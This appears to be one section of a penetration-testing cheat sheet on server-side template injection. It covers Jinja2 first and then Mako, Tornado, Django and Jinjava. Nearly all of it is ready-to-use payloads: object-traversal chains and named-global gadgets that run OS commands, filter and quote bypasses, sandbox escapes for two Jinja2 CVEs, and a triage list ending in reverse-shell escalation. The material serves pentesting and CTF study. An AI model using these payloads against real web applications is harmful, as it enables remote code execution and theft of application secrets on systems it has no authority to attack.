# Jinja2 (and Python engines) — deep dive

Jinja2 (Flask's default) is the SSTI you will meet most, and the richest to exploit.
Flask's `render_template_string()` / `render_template()` use the **non-sandboxed**
environment, so a confirmed `{{7*7}}` almost always means RCE is reachable. This file
covers the object-traversal model, the reliable gadgets, the `{% %}`-only path, and the
`|attr`/subscript bypasses. Sources: [PortSwigger research](https://portswigger.net/research/server-side-template-injection),
[HackTricks — Jinja2](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection#jinja2-python),
[PayloadsAllTheThings — Jinja2](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#jinja2).

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## 1. Confirm + fingerprint

```
{{7*7}}      → 49
{{7*'7'}}    → 7777777          ★ distinguishes Jinja2 (Python) from Twig (PHP → 49)
{{config}}   → Flask Config object (SECRET_KEY, DB URI often visible)   ⚑ info-disc on its own
{{self}} / {{cycler}} / {{lipsum}} / {{request}}  → these globals exist in Flask/Jinja
```

## 2. The mental model — climb from a literal to `os`

Every Jinja2 RCE is the same idea: start from an object you can name in a template, walk
its Python attributes up to `object`, enumerate `object.__subclasses__()`, and reach a
class (or module) that can run commands.

```
'' (str)  →  .__class__ (str)  →  .__mro__[1] / .__base__  (object)
          →  .__subclasses__()  (every loaded class)
          →  a useful one: subprocess.Popen  OR  os._wrap_close (holds os module)
```

Equivalent entry points (any one works): `''`, `()`, `[]`, `{}`, `request`, `config`,
`cycler`, `lipsum`, `joiner`, `namespace`, `get_flashed_messages`, `url_for`.

## 3. Canonical subclasses chain

**▸ Step 1 — enumerate** (find the index you need; it varies by Python build):
```
{{''.__class__.__mro__[1].__subclasses__()}}
{{[].__class__.__base__.__subclasses__()}}
```
Look for `subprocess.Popen` or `<class 'os._wrap_close'>` and note its index `‹N›`.

**▸ Step 2a — via `Popen`:**
```
{{''.__class__.__mro__[1].__subclasses__()[‹N›]('id',shell=True,stdout=-1).communicate()}}
```

**▸ Step 2b — via `os._wrap_close` (holds the `os` module in its globals):**
```
{{''.__class__.__mro__[1].__subclasses__()[‹N›].__init__.__globals__['system']('id')}}
{{''.__class__.__mro__[1].__subclasses__()[‹N›].__init__.__globals__['popen']('id').read()}}
```

⚑ The index `‹N›` is environment-specific. In CTF/lab you can brute it; in the field,
prefer the **named-global gadgets** below, which skip indexing entirely.

## 4. Named-global gadgets (no brute-forced index) — prefer these ★

Flask/Jinja register several globals whose `__globals__` already contain `os`:

```
▸ lipsum:   {{lipsum.__globals__['os'].popen('id').read()}}                         ★ most reliable
▸ cycler:   {{cycler.__init__.__globals__.os.popen('id').read()}}
▸ joiner:   {{joiner.__init__.__globals__.os.popen('id').read()}}
▸ namespace:{{namespace.__init__.__globals__.os.popen('id').read()}}
▸ request:  {{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
▸ config:   {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
▸ flashed:  {{get_flashed_messages.__globals__.__builtins__.__import__('os').popen('id').read()}}
▸ url_for:  {{url_for.__globals__.os.popen('id').read()}}
```

`lipsum` and `cycler` are present in a bare Jinja2 environment (not just Flask), so they
are the best first try when you are unsure of the framework.

## 5. `|attr` and subscript bypasses

When `.` is filtered, or attribute names get mangled/encoded, switch access style:

```
▸ Subscript:  {{''['__class__']['__mro__'][1]['__subclasses__']()}}
▸ |attr:      {{()|attr('__class__')|attr('__base__')|attr('__subclasses__')()}}
▸ |attr + hex-escaped dunder (beats '_' filters): {{lipsum|attr('\x5f\x5fglobals\x5f\x5f')}}
▸ |attr + concat (beats keyword filters):         {{lipsum|attr('__glo'+'bals__')}}
```

★ `|attr()` is also the vector for the **SandboxedEnvironment** escapes
[CVE-2024-56326](https://www.sentinelone.com/vulnerability-database/cve-2024-56326/) and
[CVE-2025-27516](https://advisories.gitlab.com/pypi/jinja2/CVE-2025-27516/): the sandbox
blocks a direct `.format()` call, but `|attr('format')` fetches the method by reference
and skips the check (fixed in Jinja2 3.1.5 / 3.1.6 respectively):
```
{{ ("{0.__init__.__globals__[os].popen(id).read()}"|attr("format"))(cycler) }}    # concept; adapt indices
```

## 6. `{% %}`-only (no `{{ }}`) and no-output paths

When `{{` is blocked but `{%` is allowed:
```
▸ Print from a statement:  {% print(lipsum.__globals__['os'].popen('id').read()) %}
▸ Boolean/time oracle:     {% if lipsum.__globals__.os.popen('sleep 10').read() %}x{% endif %}
▸ set + implicit render:   {% set x = lipsum.__globals__.os.popen('id').read() %}{{x}}   (if {{ later allowed)
```

## 7. Quote-less / char-code construction

When `'` and `"` are both filtered (common WAF rule), build strings from existing data:
```
▸ Slice a literal out of a repr (Kettle):
  {{self._TemplateReference__context.cycler.__init__.__globals__.os.popen(
      self.__init__.__globals__.__str__()[‹a›:‹b›]).read()}}
▸ Build chars with dict/list tricks (no quotes):
  {{ (lipsum|attr((((()|attr(request.args.g1)))))) }}&g1=__globals__   # smuggle the name via a param
▸ request.args keyword smuggling: {{request|attr(request.args.a)|attr(request.args.b)}}&a=application&b=__globals__
```

## 8. Mako (Pyramid, etc.) — arbitrary Python, no traversal

Mako executes Python directly; there is nothing to climb:
```
<%import os%>${os.popen('id').read()}
${self.module.cache.util.os.popen('id').read()}
${__import__('os').popen('id').read()}
<%! import os %>${os.popen('id').read()}
```
Detect: `${7*7}`→49 **and** a `<% %>` block runs Python.

## 9. Tornado — `{% import %}`

```
{% import os %}{{ os.popen('id').read() }}
{{ handler.settings }}              # leaks cookie_secret / app settings  ⚑ enables cookie forgery
```

## 10. Django DTL — sandboxed (info-disc first)

Django templates deliberately forbid arbitrary attribute access and arithmetic, so direct
RCE is normally **not** available. What you *can* do:
```
{{7*7}}            → fails (no math)        {{7|add:7}} → 14 (filters still work)
{{settings.SECRET_KEY}}   → usually blocked (settings not in context by default)
{{request}} / {{request.META}}  → info disclosure if request is in context
{% debug %}        → dumps variables/context in debug mode
{% load %} abuse / custom tags → RCE only if a dangerous custom tag/filter is registered
```
Treat Django SSTI as **information disclosure / SSRF-via-tag** unless a vulnerable custom
tag is present. Confirm the engine is actually Django (not Jinja2 used in a Django app).

## 11. Jinjava (HubSpot, runs on the JVM)

Looks like Jinja2 but Java-backed; the Python traversal does **not** apply. Gadgets reach
Java reflection / allowlisted classes, and new CVEs keep breaking the allowlist — e.g.
[CVE-2026-25526 (Jinjava file read via patch-diff'd expression)](https://av4nth1ka.github.io/jinjava-rce-cve-2026-25526).
Fingerprint: Jinja-style `{{ }}`/`{% %}` but `{{7*'7'}}` errors and stack traces are
Java. Attack it like a Java expression engine (`05`) with the version's known bypass.

---

## Jinja2 triage order (fastest path)

1. `{{7*7}}` → 49, `{{7*'7'}}` → 7777777 (confirm Jinja2).
2. `{{lipsum.__globals__['os'].popen('id').read()}}` ★ — works on most Flask apps outright.
3. Blocked? Switch access style: `|attr`, subscript, concat, hex-escaped dunders (`§5`).
4. Quotes filtered? Char-code / repr-slice / `request.args` smuggling (`§7`).
5. `{{` filtered? `{% print(...) %}` (`§6`).
6. Sandboxed (`SandboxedEnvironment`)? Version-check for CVE-2024-56326 / CVE-2025-27516
   and use the `|attr('format')` escape (`§5`, and `07`).
7. Escalate: file read/write, config dump, reverse shell (`09`).
